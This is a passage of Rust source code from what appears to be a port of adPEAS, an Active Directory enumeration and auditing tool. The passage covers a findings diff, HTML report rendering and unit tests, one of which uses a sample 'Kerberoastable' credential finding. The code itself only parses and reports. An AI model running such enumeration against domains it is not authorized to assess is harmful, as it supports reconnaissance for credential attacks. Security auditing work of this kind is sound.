    let cur = load(&argv[3])?;
    let base_keys: std::collections::HashSet<String> = base.iter().map(key).collect();
    let cur_keys: std::collections::HashSet<String> = cur.iter().map(key).collect();
    let mut added = 0;
    for f in &cur {
        if !base_keys.contains(&key(f)) {
            added += 1;
            println!("[+] NEW  {}", key(f).replace('|', " "));
        }
    }
    let mut removed = 0;
    for f in &base {
        if !cur_keys.contains(&key(f)) {
            removed += 1;
            println!("[-] GONE {}", key(f).replace('|', " "));
        }
    }
    println!("Diff summary: {} new, {} removed (baseline {}, current {})", added, removed, base.len(), cur.len());
    Ok(())
}

fn main() {
    if let Err(e) = run() {
        eprintln!("adpeas: {:#}", e);
        std::process::exit(1);
    }
}

fn html_escape(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

fn render_html(base: &str, findings: &[Finding]) -> String {
    let mut rows = String::new();
    for f in findings {
        rows.push_str(&format!(
            "<tr><td>{}</td><td>{}</td><td>{}</td><td>{}</td></tr>\n",
            html_escape(f.sev),
            html_escape(f.module),
            html_escape(&f.title),
            html_escape(&f.detail)
        ));
    }
    format!(
        "<!DOCTYPE html>\n<html><head><meta charset=\"utf-8\"><title>adPEAS report - {}</title>\
         <style>body{{font-family:sans-serif}}table{{border-collapse:collapse}}td,th{{border:1px solid #999;padding:4px 8px}}</style></head>\
         <body><h1>adPEAS (Rust port) report</h1><p>Base: {}</p><table><tr><th>Severity</th><th>Module</th><th>Finding</th><th>Detail</th></tr>\n{}</table></body></html>\n",
        html_escape(base),
        html_escape(base),
        rows
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(dn: &str, attrs: &[(&str, &[&[u8]])]) -> Entry {
        let mut m = std::collections::BTreeMap::new();
        for (k, vs) in attrs {
            m.insert(k.to_lowercase(), vs.iter().map(|v| v.to_vec()).collect());
        }
        Entry { dn: dn.to_string(), attrs: m }
    }

    #[test]
    fn attribute_helpers() {
        let e = entry(
            "CN=x,DC=lab",
            &[
                ("sAMAccountName", &[b"alice"]),
                ("userAccountControl", &[&[0x00, 0x02, 0x00, 0x00]]),
                ("pwdLastSet", &[&[0u8; 8]]),
            ],
        );
        assert_eq!(entry_str(&e, "sAMAccountName").unwrap(), "alice");
        assert_eq!(uac(&e), 0x200);
        assert_eq!(entry_u64(&e, "pwdLastSet"), Some(0));
        assert_eq!(dn_cn(&e.dn), "x");
    }

    #[test]
    fn rid_and_time_helpers() {
        assert_eq!(sid_rid("S-1-5-21-1-2-3-512"), Some(512));
        assert_eq!(filetime_to_unix(0), 0);
        assert_eq!(filetime_to_unix(u64::MAX), 0);
        // 2021-11-30 21:48:42 UTC
        assert_eq!(filetime_to_unix((1_638_308_922 + 11_644_473_600) * 10_000_000), 1_638_308_922);
    }

    #[test]
    fn finding_json() {
        let f = Finding::new("HIGH", "Creds", "Kerberoastable: bob", "SPN cifs/x");
        let j = f.to_json();
        assert_eq!(j["severity"], "HIGH");
        assert_eq!(j["module"], "Creds");
    }
}
